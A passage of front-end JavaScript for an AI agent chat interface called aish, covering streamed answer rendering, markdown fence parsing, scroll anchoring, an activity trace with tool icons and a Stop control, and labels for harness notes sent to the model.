  if (t && !t.userToggled && t.el.classList.contains("live") && t.el.classList.contains("open")) {
    t.el.classList.remove("open");
    return true;
  }
  return false;
}
// [ANSWERING-COLLAPSE-END]

function onToken(text) {
  // A replay replaced the transcript while this turn was streaming (see
  // resetLiveTurn). The rule: abandon drops the STALE LIVE tail, but REPLAYED
  // content is authoritative and re-opens the turn.
  //
  // The distinction is load-bearing, not a nicety. The server's hot transcript
  // records tokens (merging consecutive ones), so the ordinary same-session
  // reconnect — a phone unlock during a long answer — replays the partial answer
  // as a `token` event, and the loop thread makes that snapshot contiguous with
  // the live tail that follows. Rebuilding from it restores the bubble exactly;
  // dropping it would blank the answer until `done`, which for a long task is
  // minutes of missing content on the most common recovery path there is.
  // A live token is the other case: its bubble is gone, so painting it alone
  // would show a truncated answer AND (via sawAnswer) suppress the `done` render
  // that carries the whole text.
  if (answerAbandoned) {
    if (!replaying) return;
    answerAbandoned = false;
  }
  sawAnswer = true;
  // [ANSWER-OPEN-START]
  if (!answerEl) {
    answerEl = addMsg("answer md", "");
    answerText = "";
    answerStableLen = 0;
    answerStableNodes = 0;
    answerCardIds = new Set();
    // The reply itself is the reading anchor: anchorAnswer scrolls only until
    // its top reaches the top of the screen, so the view rises while the answer
    // is still short and then locks with the answer owning the whole viewport.
    turnAnchorEl = answerEl;
    // The live "Thinking…" step is the last row on the timeline when the reply
    // starts streaming; relabel it so it reads as the answer landing, not more
    // thinking, and mark it so finishTrace finalizes it in place ("Answered")
    // instead of dropping the live thinking row.
    if (currentTrace && currentTrace.thinkingRow) {
      currentTrace.thinkingRow.titleEl.textContent = "Answering…";
      currentTrace.thinkingRow.isAnswer = true;
    }
    if (currentTrace) {
      currentTrace.answering = true;
      updateTraceHead(currentTrace);
    }
    // Entering "Answering…" collapses the open timeline to its summary (#168).
    collapseTimelineForAnswering(currentTrace);
    // Bring a LIVE reply on screen — the one you just asked for. A REPLAYED
    // token is a reconstruction of a turn you have already seen, and forcing
    // this would override the resting position onReplay is about to choose
    // (the reading position it restores, or the tail): a reload would land you
    // at the top of the last answer no matter where you had been reading. The
    // flag is read at SCHEDULE time — inside the callback the replay loop has
    // long since reset it.
    if (!replaying) requestAnimationFrame(() => anchorAnswer(true));
  }
  // [ANSWER-OPEN-END]
  answerText += text;
  if (!answerRenderQueued) {
    answerRenderQueued = true;
    requestAnimationFrame(renderAnswerFrame);
  }
}

function renderAnswerFrame() {
  answerRenderQueued = false;
  if (!answerEl) return; // answer already closed (and flushed) this frame
  renderAnswerNow();
  anchorAnswer(); // rises to the anchor, then self-limits — see anchorAnswer
}

// The element that marks the START of the current turn's response — the answer
// bubble once it exists, else the user's own bubble.
let turnAnchorEl = null;

// Keep that anchor pinned to the TOP of the viewport and let the rest of the
// answer flow in below the fold — so you read from the beginning instead of the
// view jumping to the bottom and making you scroll back up.
//
// This is also the whole of the "scroll until it fills, then stop" rule, and it
// is a consequence of the clamp below rather than a mode: while the turn's
// content is shorter than a screen the target clamps to the very bottom, so the
// view rises as text arrives; the moment the anchor can actually reach the top
// the target stops moving, and since the anchor's own top never moves once
// content is only appended BELOW it, nothing scrolls again for the rest of the
// turn. No follow flag, no "stop chasing" branch.
function anchorAnswer(force) {
  const anchor = turnAnchorEl && turnAnchorEl.isConnected ? turnAnchorEl : null;
  if (!anchor) { scrollToEnd(force); return; }
  // getBoundingClientRect, not offsetTop: robust regardless of offsetParent —
  // put the anchor's top a hair below the container's top.
  const delta = anchor.getBoundingClientRect().top - messagesEl.getBoundingClientRect().top;
  const target = Math.max(0, Math.min(
    messagesEl.scrollTop + delta - 6,
    messagesEl.scrollHeight - messagesEl.clientHeight
  ));
  // Scroll DOWN to bring the anchor to the top; never past it (don't chase the
  // streaming answer's bottom — the reader starts from the top and scrolls).
  if (force || messagesEl.scrollTop < target) messagesEl.scrollTop = target;
  updateScrollButton();
  updateEmptyHint();
}

function renderAnswerNow() {
  const boundary = stableBoundary(answerText);
  while (answerEl.childNodes.length > answerStableNodes) answerEl.lastChild.remove();
  if (boundary > answerStableLen) {
    // The prefix is frozen DOM, so its cards are permanent and commit their
    // claims straight into the answer's set ([ONE-CARD]).
    answerEl.appendChild(renderMarkdown(answerText.slice(answerStableLen, boundary), answerCardIds));
    answerStableLen = boundary;
    answerStableNodes = answerEl.childNodes.length;
  }
  // The tail is thrown away and re-rendered on every token, so it gets a COPY:
  // claims made there must not survive into the next render, or the card would
  // demote itself to a plain link one token after it appeared.
  answerEl.appendChild(renderMarkdown(answerText.slice(answerStableLen), new Set(answerCardIds)));
}

// A fence opens on a run of 3+ backticks or tildes. Per CommonMark, the
// closing line must reuse the SAME character, be at least as long, and carry
// no trailing info string — so a shorter/different marker nested inside (e.g.
// the model demonstrating markdown syntax with its own example fence) can't
// masquerade as the outer close and desync everything parsed after it (#80).
// Shared by stableBoundary and renderMarkdown so the two fence-trackers can't
// drift apart and disagree on where a block actually ends.
// The info string allows hyphens (valid per CommonMark, and needed for the
// aish-issue feedback block, #110) — not just \w, which stops at a hyphen.
// Up to 3 leading spaces are allowed (CommonMark), which is load-bearing for
// blocks nested in a list (#172): the list parser strips exactly the item's
// content column, so a fence the model indented by 4 under a `2. ` marker
// arrives here still carrying 1 space. Demanding column 0 made it leak as
// literal text. The same 0-3 allowance is applied to the other block markers
// below (heading, quote, table) for the same reason.
const FENCE_RE = /^( {0,3})(`{3,}|~{3,})([\w-]*)\s*$/;
function fenceOpen(line) {
  const m = line.match(FENCE_RE);
  return m ? { ch: m[2][0], len: m[2].length, lang: m[3], indent: m[1].length } : null;
}
function fenceCloses(line, fence) {
  const m = line.match(FENCE_RE);
  return Boolean(m) && m[3] === "" && m[2][0] === fence.ch && m[2].length >= fence.len;
}
// A fenced block's content loses the opening fence's own indentation (up to
// that many spaces) — otherwise a nested fence indents every code line.
function dedent(line, n) {
  let k = 0;
  while (k < n && line[k] === " ") k++;
  return line.slice(k);
}

// Offset where the stable prefix ends: just past the last blank line that is
// outside a code fence and already followed by another line (a trailing
// blank may still grow into a paragraph continuation). Blocks never span a
// blank line except fenced code, so splitting here renders identically to a
// full parse.
function stableBoundary(text) {
  const lines = text.split("\n");
  let boundary = 0;
  let pos = 0;
  let fence = null;
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    if (fence) {
      if (fenceCloses(line, fence)) fence = null;
    } else {
      const open = fenceOpen(line);
      if (open) fence = open;
      else if (line.trim() === "" && i < lines.length - 1) {
        boundary = pos + line.length + 1;
      }
    }
    pos += line.length + 1;
  }
  return boundary;
}

// [ANSWER-CLOSE-START]
// The orderly end of a bubble: flush, decorate, release. resetLiveTurn is the
// DISORDERLY one (the transcript is being replaced under it) — between them they
// are the only writers of answerEl besides the token path that opens it.
//
// `interim` closes a NARRATION delivery (#212) instead of an answer. The tool
// row is the deliverable's row — copy, export, fork, regenerate, 👍/👎 — and
// every one of those names the turn's ANSWER: the fork names the record the
// turn promoted to its answer ([FORK-ANCHOR]), regenerate re-runs the prompt,
// and a rating must bind to the turn rather than fragment across however many
// times the model spoke on the way there. So an interim bubble gets no row at
// all; it is marked instead, and reads as progress.
// `answerId` names the record this bubble came from (#229) and is known only to
// `done` — a bubble closed by anything else (the next user turn, a rebuild) is
// one whose turn never reported an id, and its Fork falls back to the ordinal.
function closeAnswer(interim, answerId) {
  // A finished answer (streaming ends, or something else interrupts the
  // block) gets its copy/read-aloud row; mid-stream re-renders would clobber it.
  const closed = answerEl;
  if (answerEl) {
    renderAnswerNow(); // flush any tokens still waiting on the next frame
    highlightFences(answerEl); // the answer is settled now — safe to tokenize fences once
    if (interim) answerEl.classList.add("interim");
    else if (answerText.trim()) {
      attachAnswerTools(answerEl, answerText, lastUserPrompt, answerId);
    }
  }
  answerEl = null;
  answerText = "";
  return closed; // the bubble just settled, for whoever must act on it ([MESSAGE-ACTIONS])
}
// [ANSWER-CLOSE-END]

// [DELIVERY-START]
// One thing said on the way to the answer (#212) is over: close its bubble so
// the next thing said gets its own, instead of a whole task arriving as one
// paragraph that grew for four minutes.
//
// The text rides the event for the same reason `done` carries `result`: the
// tokens may never have arrived. A bound turn cannot stream them at all (Verify
// buffers every token, and whether a turn is the ANSWER is only knowable once
// its tool calls arrive), and a mid-stream replay drops the stale live tail —
// in both cases `sawAnswer` is false and this is the only copy there is.
function onDelivery(event) {
  if (!sawAnswer && event.text) {
    // Complete and authoritative, so it paints even over an abandoned turn —
    // unlike a lone live token, which would be a truncated fragment. Clearing
    // the flag first is what lets it through onToken's own drop guard.
    answerAbandoned = false;
    onToken(event.text);
  }
  closeAnswer(true); // flushes whatever is still queued for the next frame
  // The turn goes on: the next delivery, and the answer itself, are fresh
  // bubbles. Both flags describe the bubble just closed, not the turn.
  sawAnswer = false;
  answerAbandoned = false;
}
// [DELIVERY-END]

function onDone(event) {
  // How long THIS answer took, for the readout under it — a wall-clock measure,
  // so it is meaningful only for a turn we watched run. A replayed turn now
  // carries a real origin (it is what the live clock counts from), and the time
  // since then is the age of the transcript, not the length of the turn.
  answerTiming = !replaying && turnStart ? (Date.now() - turnStart) / 1000 : 0;
  let answered = null;
  if (!sawAnswer && event.result) {
    const el = addMsg("answer md", "");
    el.replaceChildren(renderMarkdown(event.result));
    highlightFences(el);
    attachAnswerTools(el, event.result, lastUserPrompt, event.answer);
    answered = el;
  }
  answered = closeAnswer(false, event.answer) || answered;
  // [MESSAGE-ACTIONS]: armed after the last re-render, on this answer alone.
  settleItemActions(event, answered);
  answerAbandoned = false; // this turn is over; the next one streams normally
  maybeSpeakReply(); // voice-in → voice-out: auto-read a reply to a dictated message (#97)
  // A `done` with no answer and no record to name ends the turn with nothing:
  // a card that drew nothing is dropped rather than titled ([TRACE-CLOSE]).
  finishTrace(false, !event.result && !event.answer);
  turnStart = 0; // no turn is running; the next card must not inherit this clock
  if (event.sources && event.sources.length) addSources(event.sources);
  if (!replaying) setBusy(false); // hello's word stands over a replayed ending (see the `user` case)
  // Settle the view on the response start (the collapsed trace is now smaller);
  // never on the bottom of a long answer.
  if (!replaying) requestAnimationFrame(() => anchorAnswer(true));
  notify("aish — answer ready", event.result);
}

// The server had nothing running for this session when Stop was pressed (#48).
// The foreground may be wedged showing "working" (e.g. a terminal event that
// never landed) — reconcile it to idle quietly: collapse any live trace and
// clear busy WITHOUT the red "task failed" box, red dot, or notification a
// real `error` carries. Stop thus always succeeds instead of dead-ending.
function onStopped() {
  closeAnswer();
  finishTrace(false, true); // an empty ending: a card that drew nothing is dropped, not titled
  turnStart = 0;
  setBusy(false);
}

function addSources(sources) {
  const details = document.createElement("details");
  details.className = "sources";
  const summary = document.createElement("summary");
  summary.textContent = `Sources (${sources.length})`;
  details.appendChild(summary);
  for (const source of sources) {
    const row = externalAnchor(source.url);
    row.className = "source-row";
    const name = document.createElement("span");
    name.className = "source-name";
    let host = source.url;
    try { host = new URL(source.url).hostname; } catch { /* keep full url */ }
    name.textContent = source.title || host;
    const url = document.createElement("span");
    url.className = "source-url";
    url.textContent = source.url;
    row.append(name, url);
    details.appendChild(row);
  }
  messagesEl.appendChild(details);
  scrollToEnd();
}

// The status channel: unrecorded, live-only phase facts about the running
// model call — a phase label ("thinking", "wrapping up"), a streaming thinking
// gist, and the count of tokens streamed so far. All of it is DATA written onto
// the live card; the header derives every string ([TRACE-STATUS]). It used to be
// the bottom status line's whole text (#398), and the card is where the reader
// looks now. No card means a turn this view never saw start (its `user` event
// fell outside the replay window): the first step builds one, and a status
// alone must not — it is a moment, not a turn.
function onStatus(event) {
  const t = currentTrace;
  if (!t) return;
  if (event.state === "idle") {
    t.liveLabel = null;
    t.liveTokens = 0;
  } else {
    if (event.note) t.liveGist = event.note;
    t.liveLabel = event.label || null;
    if (event.tokens) t.liveTokens = event.tokens;
  }
  updateTraceHead(t);
}

let clientBusy = false;
let pendingCards = 0;

// The ONE derivation of "an approval is pending" for its two readers: the live
// card's status line (Waiting for approval…, and Stop stays on that head) and
// the body class that lets the sticky card yield — while a card waits the model
// is blocked, nothing streams, so the trace drops its pin rather than hovering
// over the approval card's own buttons (CSS). Called wherever `pendingCards`
// changes; the two used to be written from different places and could disagree.
function syncPendingApproval() {
  document.body.classList.toggle("awaiting-approval", pendingCards > 0);
  if (currentTrace) {
    currentTrace.waitingApproval = pendingCards > 0;
    updateTraceHead(currentTrace);
  }
}

// Header status dot (#61): red when the socket is down or the last turn
// errored (can't reach/use the model), green + glow while working, green +
// static when connected and idle.
let connOk = false;
let taskErrored = false;
function updateDot() {
  const dot = document.querySelector(".model-dot");
  if (!dot) return;
  const bad = !connOk || taskErrored;
  dot.classList.toggle("bad", bad);
  dot.classList.toggle("working", !bad && clientBusy);
}

// Busy is a fact about the connection's dot and about what a reader may do
// (rerun, fork); everything a turn SHOWS while it runs lives on its card.
function setBusy(busy) {
  clientBusy = busy;
  updateDot();
}

// ---- activity trace ------------------------------------------------------
// One collapsible group per task, built from structured `step` events. Live
// while the task runs (spinner, streaming output into the running step),
// collapsed to a one-line summary when it finishes. Replays deterministically
// because the steps are recorded events like everything else.
let currentTrace = null;

const TRACE_ICONS = {
  thinking: (c) => `<path d="M9 4.5A4 4 0 0 0 5.5 10 3.5 3.5 0 0 0 6 16.5 3.5 3.5 0 0 0 12 18a3.5 3.5 0 0 0 6-1.5A3.5 3.5 0 0 0 18.5 10 4 4 0 0 0 15 4.5a3 3 0 0 0-6 0z" fill="none" stroke="${c}" stroke-width="1.5"/><path d="M12 5v13" stroke="${c}" stroke-width="1.5"/>`,
  knowledge: (c) => `<path d="M12 3.5 14 8.6l5.5.4-4.2 3.6 1.3 5.4L12 15.4 7.4 18l1.3-5.4L4.5 9l5.5-.4z" fill="${c}" stroke="${c}" stroke-width="1" stroke-linejoin="round"/>`,
  web: (c) => `<circle cx="11" cy="11" r="6.5" fill="none" stroke="${c}" stroke-width="1.7"/><path d="M16 16l4 4" stroke="${c}" stroke-width="1.7" stroke-linecap="round"/>`,
  command: (c) => `<path d="M4 17.5V6.5a2 2 0 0 1 2-2h12a2 2 0 0 1 2 2v11a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2z" fill="none" stroke="${c}" stroke-width="1.6"/><path d="M7.5 9l3 3-3 3M13 15h4" stroke="${c}" stroke-width="1.6" fill="none" stroke-linecap="round" stroke-linejoin="round"/>`,
  denied: (c) => `<path d="M4 17.5V6.5a2 2 0 0 1 2-2h12a2 2 0 0 1 2 2v11a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2z" fill="none" stroke="${c}" stroke-width="1.6"/><path d="M8.5 8.5l7 7M15.5 8.5l-7 7" stroke="${c}" stroke-width="1.6" stroke-linecap="round"/>`,
  doc: (c) => `<path d="M7 3.5h6.5L18 8v11a1.5 1.5 0 0 1-1.5 1.5h-9A1.5 1.5 0 0 1 6 19V5A1.5 1.5 0 0 1 7 3.5z" fill="none" stroke="${c}" stroke-width="1.6"/><path d="M13 3.5V8h4.5" fill="none" stroke="${c}" stroke-width="1.6"/>`,
  write: (c) => `<path d="M12 19.5h8" stroke="${c}" stroke-width="1.8" stroke-linecap="round"/><path d="M15.5 5.2a1.7 1.7 0 0 1 2.4 2.4l-8.3 8.3-3.2.8.8-3.2z" fill="none" stroke="${c}" stroke-width="1.7" stroke-linejoin="round"/>`,
  check: (c) => `<path d="M5 12.5l4 4 10-10.5" fill="none" stroke="${c}" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round"/>`,
  chat: (c) => `<path d="M4.5 6.5a2 2 0 0 1 2-2h11a2 2 0 0 1 2 2v7a2 2 0 0 1-2 2H10l-4 3.5V15.5H6.5a2 2 0 0 1-2-2z" fill="none" stroke="${c}" stroke-width="1.6" stroke-linejoin="round"/>`,
  folder: (c) => `<path d="M3.5 6.8a2 2 0 0 1 2-2h3.4l2 2.2h7.6a2 2 0 0 1 2 2v8.2a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z" fill="none" stroke="${c}" stroke-width="1.6"/>`,
  dot: (c) => `<circle cx="12" cy="12" r="3.5" fill="${c}"/>`,
  // aish's own words to the model (contract §3.17): a shield for what it
  // ENFORCED, a signpost for what it steered, an "i" for what it reported.
  enforce: (c) => `<path d="M12 3.5l6.5 2.6v5.2c0 4-2.8 7.2-6.5 8.7-3.7-1.5-6.5-4.7-6.5-8.7V6.1z" fill="none" stroke="${c}" stroke-width="1.6" stroke-linejoin="round"/><path d="M12 8v4.5M12 15.6v.1" stroke="${c}" stroke-width="1.8" stroke-linecap="round"/>`,
  guide: (c) => `<path d="M12 3.5v17" stroke="${c}" stroke-width="1.6" stroke-linecap="round"/><path d="M12 6h6l2 2-2 2h-6zM12 12H6.5l-2 2 2 2H12z" fill="none" stroke="${c}" stroke-width="1.6" stroke-linejoin="round"/>`,
  inform: (c) => `<circle cx="12" cy="12" r="8" fill="none" stroke="${c}" stroke-width="1.6"/><path d="M12 11v5M12 7.8v.1" stroke="${c}" stroke-width="1.8" stroke-linecap="round"/>`,
};

function traceSvg(name, color) {
  const build = TRACE_ICONS[name] || TRACE_ICONS.dot;
  return `<svg viewBox="0 0 24 24" width="15" height="15">${build(color)}</svg>`;
}

const SPINNER = '<span class="spin"></span>';

// tool name → (friendly title, icon key, accent css var)
const TOOL_META = {
  run_command: ["run_command", "command", "--green"],
  web_search: ["Searched the web", "web", "--blue"],
  read_url: ["Read a page", "web", "--blue"],
  show_image: ["Fetched a picture", "web", "--blue"],
  recall: ["Recalled from memory", "knowledge", "--yellow"],
  read_docs: ["Read docs", "doc", "--dim"],
  read_file: ["read_file", "doc", "--dim"],
  read_skill: ["Read a skill", "knowledge", "--green"],
  write_file: ["write_file", "write", "--green"],
  edit_file: ["edit_file", "write", "--green"],
  remember: ["Saved to memory", "knowledge", "--yellow"],
  forget_memory: ["Forgot a memory", "knowledge", "--yellow"],
  create_rule: ["Wrote a rule", "knowledge", "--orange"],
  edit_rule: ["Changed a rule", "knowledge", "--orange"],
  retire_rule: ["Retired a rule", "knowledge", "--orange"],
  agent: ["Asked a subagent", "doc", "--blue"],
};

// [TRACE-TAIL-START]
// The live trace is the TAIL of the turn: your prompt, then what the model
// wrote, then what it is doing right now. That ordering can't be chosen once at
// creation — the card exists BEFORE the answer bubble does (steps arrive first),
// and every later append (answer bubbles, terminal blocks, echoes, approval
// cards) lands after it. So the position is re-established instead: scrollToEnd
// is the funnel every content-adding path already calls, which is why the move
// lives there — one enforcement point covers appends not yet written.
function keepTraceLast() {
  const el = currentTrace && currentTrace.el;
  if (!el || !el.classList.contains("live")) return;
  if (el.parentNode === messagesEl && messagesEl.lastElementChild !== el) {
    messagesEl.appendChild(el);
    pinTrace(currentTrace); // a re-inserted node can lose the pane's scroll offset
  }
}

// The pinned card overlaps the floating jump-to-latest arrow (both live just
// above the composer), so the arrow is offset by the card's measured height.
// Its height is not a constant — the status line wraps up to three lines, and
// expanding the timeline changes it outright — hence an observer rather than a
// magic number. Guarded: the choreo sandboxes have no ResizeObserver, and the
// arrow's placement is cosmetic, so absent one it simply keeps its base offset.
function measurePinnedTrace(t) {
  const set = () => document.body.style.setProperty("--live-trace-h", `${t.el.offsetHeight}px`);
  set();
  if (typeof ResizeObserver !== "function") return;
  t.sizer = new ResizeObserver(set);
  t.sizer.observe(t.el);
}

function releasePinnedTrace(t) {
  if (t.sizer) { t.sizer.disconnect(); t.sizer = null; }
  document.body.style.removeProperty("--live-trace-h");
}
// [TRACE-TAIL-END]

// [TRACE-OPEN-START]
// The live trace comes into being HERE and nowhere else — one per turn, built
// by the `user` event that opens the turn (#398), or lazily by the first step
// when that event fell outside the replay window. Its disposal is
// [TRACE-CLOSE]'s; a third writer is how a trace from one chat ended up
// collecting another's steps.
function ensureTrace() {
  if (currentTrace) return currentTrace;
  const el = document.createElement("div");
  // Collapsed while running: the header IS the status line, and the card sits at
  // the tail of the transcript pinned above the composer — a tall timeline there
  // would eat the answer's reading space. Tap the header for the steps.
  el.className = "trace live";
  const head = document.createElement("button");
  head.type = "button";
  head.className = "trace-head";
  // Order matters: the chevron follows the TEXT it discloses, and Stop owns the
  // trailing edge on its own. Two affordances at the same edge made the expand
  // tap land on Stop.
  head.innerHTML =
    `<span class="trace-status">${SPINNER}</span>` +
    `<span class="trace-headtext"><span class="trace-title">Working…</span>` +
    `<span class="trace-sub"></span></span>` +
    `<svg class="trace-chev" viewBox="0 0 24 24"><path d="M6 9.5l6 6 6-6" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/></svg>` +
    `<button type="button" class="trace-stop" aria-label="stop" title="Stop"><svg viewBox="0 0 24 24"><rect x="6" y="6" width="12" height="12" rx="2.5" fill="currentColor"/></svg></button>`;
  const body = document.createElement("div");
  body.className = "trace-body";
  // Steps live in an inner content div so the timeline rail spans the FULL
  // (scrollable) content, not just the visible slice.
  body.innerHTML = '<div class="trace-inner"><div class="trace-rail"></div></div>';
  el.append(head, body);
  const t = {
    el, head, body, inner: body.querySelector(".trace-inner"),
    started: 0, secs: 0, tokensIn: 0, tokensOut: 0,
    pending: null, thinkingRow: null,
    // The live header counts the TURN, not this card: a card built by a step
    // (the turn's start fell outside the replay window) may come minutes after
    // the turn began. `turnStart` is that turn's origin (0 when no live turn is
    // running, so a replayed or stray step can't inherit a finished turn's
    // clock); a replay rebuilding a running turn with no origin at all
    // back-dates this from the steps it replays — see accountStepTime.
    startedAt: turnStart || Date.now(),
    // Whether that origin is the turn's real start or a guess starting now. A
    // replay reconstructs the guess from the steps; a known origin must not be
    // back-dated on top of that (it is already correct, and the sum would push
    // it into the past twice).
    originKnown: !!turnStart,
    timer: null,
    // Which TURN this card belongs to (#243). Stamped at creation from the id
    // #202 already mints, so the "Full record" row addresses the turn by id
    // rather than by a position the browser would have to count — and it binds
    // the card to the turn that made it, not to whatever is current when it
    // finishes.
    turnId: currentTurnId || "",
    autoCollapsed: false, // collapsed by an approval card, to be restored after
    // Live-status DATA for the header line — strings are derived only in
    // traceStatusLine (the choreo tests run these handlers with the header
    // renderer stubbed out, so handlers must never build display text).
    turnSay: null,       // model preamble alongside this turn's tool calls
    turnGist: null,      // first line of the turn's thinking text
    liveGist: null,      // streaming thinking gist (status channel, unrecorded)
    liveLabel: null,     // the agent's phase word for the running call (status channel)
    liveTokens: 0,       // tokens streamed so far by the running call (status channel)
    running: [],         // in-flight tool_starts: {name, summary, command}
    // Rows of actions HELD for adjustment, by their `call` id, so a later step
    // carrying `replaces` can point back at the one it followed (#323). Per
    // card because `call` numbers restart with the turn — the same reason the
    // agent's own hold register is per-turn. Written by toolFinish only.
    heldRows: new Map(),
    waitingApproval: false, answering: false, stopping: false,
    userToggled: false,  // the reader took over the open/closed state
  };
  // The head toggles expand freely — even while the turn runs (#65). A manual
  // toggle is the user's choice, so clear any pending auto-restore so the
  // approval-resolved handler won't fight them by re-expanding.
  head.onclick = (e) => {
    if (e.target.closest(".trace-stop")) return;
    el.classList.toggle("open");
    t.autoCollapsed = false;
    t.userToggled = true;
  };
  head.querySelector(".trace-stop").onclick = (e) => {
    e.stopPropagation();
    // "Stopping…" says the task is coming down. Unreceipted it runs on behind
    // a header that has given up asking, with the control disabled — so the
    // claim is withdrawn and Stop becomes pressable again ([ACK-LEDGER]).
    const t = currentTrace;
    act({ type: "stop" }, { label: "the stop", lost: () => unmarkStopping(t) });
    markStopping(t); // immediate "Stopping…" feedback in the header
  };
  messagesEl.appendChild(el);
  // Deliberately NOT the scroll anchor: the anchor is what gets pinned to the
  // top of the screen, and the card now lives at the BOTTOM of the turn. The
  // answer claims it instead ([ANSWER-OPEN]).
  currentTrace = t;
  body.addEventListener("scroll", () => updateScrollHints(body));
  // One tap on a step opens its detail (#352 follow-up): delegation so a live
  // row and a finished one share the handler and rows completed DURING the turn
  // are reviewable, not only after it ends.
  body.addEventListener("click", (e) => inspectStepClick(t, e));
  currentTrace.timer = setInterval(() => updateTraceHead(currentTrace), 1000);
  updateTraceHead(t); // the head is on screen now, not at the ticker's first tick
  measurePinnedTrace(t);
  scrollToEnd();
  return currentTrace;
}
// [TRACE-OPEN-END]

// The Stop button was pressed: reflect it in the header until `done` lands.
// State, not a one-shot DOM write — the 1s ticker used to repaint "Working…"
// right over the old direct title write.
function markStopping(t) {
  if (!t) return;
  t.stopping = true;
  t.el.classList.add("stopping");
  const btn = t.el.querySelector(".trace-stop");
  if (btn) btn.disabled = true;
  updateTraceHead(t);
}

// Withdraw that claim: the stop never reached the server, so the task is still
// running and the control that asks for it must work again ([ACK-LEDGER]).
function unmarkStopping(t) {
  if (!t) return;
  t.stopping = false;
  t.el.classList.remove("stopping");
  const btn = t.el.querySelector(".trace-stop");
  if (btn) btn.disabled = false;
  updateTraceHead(t);
}

// Fade the top/bottom edge of a scroll box when there's more content there.
function updateScrollHints(box) {
  box.classList.toggle("more-above", box.scrollTop > 4);
  box.classList.toggle("more-below", box.scrollTop + box.clientHeight < box.scrollHeight - 4);
}

// Keep the newest step visible inside the height-capped live steps pane.
function pinTrace(t) {
  if (t.el.classList.contains("live")) {
    requestAnimationFrame(() => {
      t.body.scrollTop = t.body.scrollHeight;
      updateScrollHints(t.body);
    });
  }
}

// A live "how long has THIS step run" timer on the active row.
function startStepTimer(t, ref) {
  const timer = document.createElement("span");
  timer.className = "step-timer";
  timer.textContent = "0s";
  ref.titleEl.appendChild(timer);
  t.activeStartedAt = Date.now();
}
function clearStepTimer(t, ref) {
  const el = ref.titleEl.querySelector(".step-timer");
  if (el) el.remove();
  t.activeStartedAt = null;
}

// `into` is where the row lands: the timeline itself by default, or the
// under-slot of a row it belongs to (stepUnder) — a failed attempt of the model
// call that is still running draws UNDER that call's row, not beside it (#374).
function traceRow(t, iconHtml, title, sub, into) {
  const row = document.createElement("div");
  row.className = "step";
  const badge = document.createElement("span");
  badge.className = "step-badge";
  badge.innerHTML = iconHtml;
  const main = document.createElement("div");
  main.className = "step-main";
  const titleEl = document.createElement("span");
  titleEl.className = "step-title";
  titleEl.append(title); // string or node
  main.appendChild(titleEl);
  if (sub) {
    const subEl = document.createElement("span");
    subEl.className = "step-sub";
    subEl.textContent = sub;
    main.appendChild(subEl);
  }
  row.append(badge, main);
  (into || t.inner).appendChild(row);
  scrollToEnd();
  pinTrace(t);
  return { row, badge, main, titleEl };
}

// The slot UNDER a row for steps that belong to it (#374): a sibling of the
// row's `.step-main`, never inside it, so everything that reads the main —
// the gist probe on finalize, the "interrupted" note — keeps finding the
// row's own sub-lines and not a nested row's. Created on first use, so a row
// with nothing under it is byte-identical to one drawn before this existed.
function stepUnder(ref) {
  if (!ref.under) {
    ref.under = document.createElement("div");
    ref.under.className = "step-under";
    ref.row.classList.add("step-with-under");
    ref.row.appendChild(ref.under);
  }
  return ref.under;
}

// Drop a live "Thinking…" row the turn turned out not to need — but never
// what was drawn under it. A failed attempt is EVIDENCE (#261: absence is the
// one thing the record must never be), so the nested rows step out into the
// row's own place on the timeline, in order, and only then does the row go.
function retireThinkingRow(t, ref) {
  const nested = ref.under ? [...ref.under.children] : [];
  if (nested.length) ref.row.replaceWith(...nested);
  else ref.row.remove();
}

// One step's duration, booked against the turn's two clocks: `secs` is the work
// the finished header reports, `startedAt` the wall-clock origin the live header
// counts from.
//
// The back-date is what makes a mid-turn REPLAY continue the clock instead of
// restarting it. A replay rebuilds the running turn's steps out of the log (every
// reconnect — each phone unlock — does this), and the log carries no origin for
// the turn: the replayed `user` event deliberately sets none, so the rebuilt card
// would count from the reconnect and read 0:03 on a turn ten minutes old. Each
// replayed step therefore pushes the origin back by its own duration,
// reconstructing where the turn actually began. Live steps never back-date —
// `startedAt` is already the real turn start, and parallel read-only tools would
// otherwise book their overlap twice.
function accountStepTime(t, secs) {
  if (!secs) return;
  t.secs += secs;
  if (replaying && !t.originKnown) t.startedAt -= secs * 1000;
}

// The turn's real start, off a REPLAYED `user` event (epoch seconds, stamped by
// the server when the turn began).
//
// This is the origin the live clock needs and the step-sum back-date above can
// only approximate: summing steps measures the WORK, and a turn is work plus
// everything between it — the step still in flight, an approval sitting unanswered,
// the answer streaming out — so the reconstruction always came back SHORT. That is
// why swiping to another chat and back wound the clock backwards by a minute
// instead of to zero: it was never a reset, it was a re-derivation from less.
//
// 0 means "unusable" — a transcript trimmed past the turn's own user event, a log
// written before the stamp existed, or a client clock behind the server's (a start
// in the future would count DOWN) — and that keeps the step-sum as the fallback.
function replayedTurnStart(event) {
  const ms = Number(event.ts) * 1000;
  if (!Number.isFinite(ms) || ms <= 0 || ms > Date.now()) return 0;
  return ms;
}

// Which of aish's notes is which (contract §3.17): the `source` the writer
// stamped names the code that spoke — never why it spoke. A source this map
// does not know, or a note logged before sources existed, still draws: as a
// plain "aish told the model", because an unnamed note is still a note.
const HARNESS_SOURCES = {
  prefer_tool: ["guide", "Pointed it at a tool instead of the raw command"],
  plan_denial: ["guide", "Asked it to revisit the plan after your denial"],
  tool_hint: ["guide", "Pointed it at tools your comment matched"],
  answer_check: ["enforce", "Asked for the answer again — a check was not met"],
  image_check: ["inform", "Told it pictures in its answer will not display"],
  step_limit: ["enforce", "Stopped at the step limit"],
  loop_stop: ["enforce", "Stopped a repeating call"],
  stall_stop: ["enforce", "Stopped — no new progress"],
  empty_reply: ["guide", "Asked for a reply again"],
  answer_withheld: ["guide", "Held the answer — you wrote meanwhile"],
  repeat_nudge: ["guide", "Asked for a plan — calls were repeating"],
  plan_stall: ["guide", "Asked to revisit the plan"],
  plan_owner: ["guide", "Passed on your plan change"],
  tool_media: ["inform", "Told it about pictures a tool produced"],
  render_error: ["inform", "Told it a picture did not display"],
  cd: ["inform", "Told it about your /cd"],
  add_dir: ["inform", "Told it about your /add-dir"],
  console_share: ["inform", "Passed on what you shared from the console"],
  rules: ["enforce", "Told it the rules in force"],
  user_command: ["inform", "Passed on the output of your ! command"],
